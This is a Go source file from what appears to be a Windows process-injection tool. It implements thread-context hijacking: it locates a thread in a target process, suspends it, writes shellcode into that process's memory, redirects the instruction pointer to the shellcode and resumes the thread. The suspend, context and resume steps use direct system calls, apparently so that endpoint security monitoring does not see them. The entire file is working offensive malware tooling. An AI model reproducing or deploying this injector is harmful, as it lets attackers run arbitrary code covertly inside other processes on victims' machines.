//go:build windows

package injector

import (
	"fmt"
	"go-inject/internal/winsys"
	"syscall"
	"unsafe"
)

// CONTEXT_AMD64 flag set for full 64-bit context capture/restore.
const (
	contextAMD64    = uintptr(0x00100000)
	contextControl  = contextAMD64 | 0x01
	contextFull     = contextAMD64 | 0x0007
)

// CONTEXT structure — AMD64 layout as defined by winnt.h.
// Only the fields we read/write are named; the rest are padding.
// Total size: 1232 bytes.
type context struct {
	P1Home          uint64
	P2Home          uint64
	P3Home          uint64
	P4Home          uint64
	P5Home          uint64
	P6Home          uint64
	ContextFlags    uint32
	MxCsr           uint32
	SegCs           uint16
	SegDs           uint16
	SegEs           uint16
	SegFs           uint16
	SegGs           uint16
	SegSs           uint16
	EFlags          uint32
	Dr0             uint64
	Dr1             uint64
	Dr2             uint64
	Dr3             uint64
	Dr6             uint64
	Dr7             uint64
	Rax             uint64
	Rcx             uint64
	Rdx             uint64
	Rbx             uint64
	Rsp             uint64
	Rbp             uint64
	Rsi             uint64
	Rdi             uint64
	R8              uint64
	R9              uint64
	R10             uint64
	R11             uint64
	R12             uint64
	R13             uint64
	R14             uint64
	R15             uint64
	Rip             uint64
	_               [512 + 96 + 8]byte // XMM / vector / vector control / debug
}

var (
	procCreateToolhelp32Snap = modKernel32.NewProc("CreateToolhelp32Snapshot")
	procThread32First        = modKernel32.NewProc("Thread32First")
	procThread32Next         = modKernel32.NewProc("Thread32Next")
)

type threadEntry32 struct {
	dwSize             uint32
	cntUsage           uint32
	th32ThreadID       uint32
	th32OwnerProcessID uint32
	tpBasePri          int32
	tpDeltaPri         int32
	dwFlags            uint32
}

// firstThreadOf returns the first thread ID belonging to pid, or 0.
func firstThreadOf(pid uint32) uint32 {
	snap, _, _ := procCreateToolhelp32Snap.Call(0x4, 0) // TH32CS_SNAPTHREAD
	if snap == ^uintptr(0) {
		return 0
	}
	defer procCloseHandleKernel.Call(snap)
	var te threadEntry32
	te.dwSize = uint32(unsafe.Sizeof(te))
	r, _, _ := procThread32First.Call(snap, uintptr(unsafe.Pointer(&te)))
	for r != 0 {
		if te.th32OwnerProcessID == pid {
			return te.th32ThreadID
		}
		te.dwSize = uint32(unsafe.Sizeof(te))
		r, _, _ = procThread32Next.Call(snap, uintptr(unsafe.Pointer(&te)))
	}
	return 0
}

// openThread opens a thread handle with THREAD_ALL_ACCESS via NtOpenThread.
// Falls back to OpenThread (kernel32) since NtOpenThread is not commonly used
// and the SSN wasn't added to winsys to keep scope focused.
var procOpenThread = modKernel32.NewProc("OpenThread")
var procCloseHandleKernel = modKernel32.NewProc("CloseHandle")

func openThreadHandle(tid uint32) uintptr {
	h, _, _ := procOpenThread.Call(0x1FFFFF, 0, uintptr(tid))
	return h
}

// injectHijack performs thread context hijack injection:
//  1. Find a thread in the target process
//  2. Suspend it (NtSuspendThread)
//  3. Capture its CONTEXT (NtGetContextThread)
//  4. Allocate + write + protect shellcode in target process
//  5. Overwrite RIP to point at shellcode
//  6. Set context (NtSetContextThread)
//  7. Resume (NtResumeThread)
func injectHijack(sc []byte, opts Options) error {
	tid := firstThreadOf(opts.PID)
	if tid == 0 {
		return fmt.Errorf("no thread found in pid %d", opts.PID)
	}

	hProc, err := openTarget(opts.PID)
	if err != nil {
		return err
	}
	defer closeHandle(hProc)

	hThread := openThreadHandle(tid)
	if hThread == 0 {
		return fmt.Errorf("OpenThread(tid=%d) failed", tid)
	}
	defer closeHandle(hThread)

	// Suspend
	var suspendCount uint32
	st := winsys.DoSyscall(winsys.SSNNtSuspendThread,
		hThread, uintptr(unsafe.Pointer(&suspendCount)),
		0, 0, 0, 0, 0, 0, 0, 0, 0)
	if st != 0 {
		return fmt.Errorf("NtSuspendThread: 0x%08x", st)
	}

	// Capture context
	var ctx context
	ctx.ContextFlags = uint32(contextFull)
	st = winsys.DoSyscall(winsys.SSNNtGetContextThread,
		hThread, uintptr(unsafe.Pointer(&ctx)),
		0, 0, 0, 0, 0, 0, 0, 0, 0)
	if st != 0 {
		winsys.DoSyscall(winsys.SSNNtResumeThread, hThread, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0)
		return fmt.Errorf("NtGetContextThread: 0x%08x", st)
	}

	// Allocate + write shellcode
	addr, err := allocWriteProtect(hProc, sc)
	zero(sc)
	if err != nil {
		winsys.DoSyscall(winsys.SSNNtResumeThread, hThread, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0)
		return err
	}

	// Redirect RIP
	ctx.Rip = uint64(addr)
	st = winsys.DoSyscall(winsys.SSNNtSetContextThread,
		hThread, uintptr(unsafe.Pointer(&ctx)),
		0, 0, 0, 0, 0, 0, 0, 0, 0)
	if st != 0 {
		winsys.DoSyscall(winsys.SSNNtResumeThread, hThread, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0)
		return fmt.Errorf("NtSetContextThread: 0x%08x", st)
	}

	winsys.DoSyscall(winsys.SSNNtResumeThread, hThread, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0)
	_ = syscall.GetLastError() // discard
	return nil
}
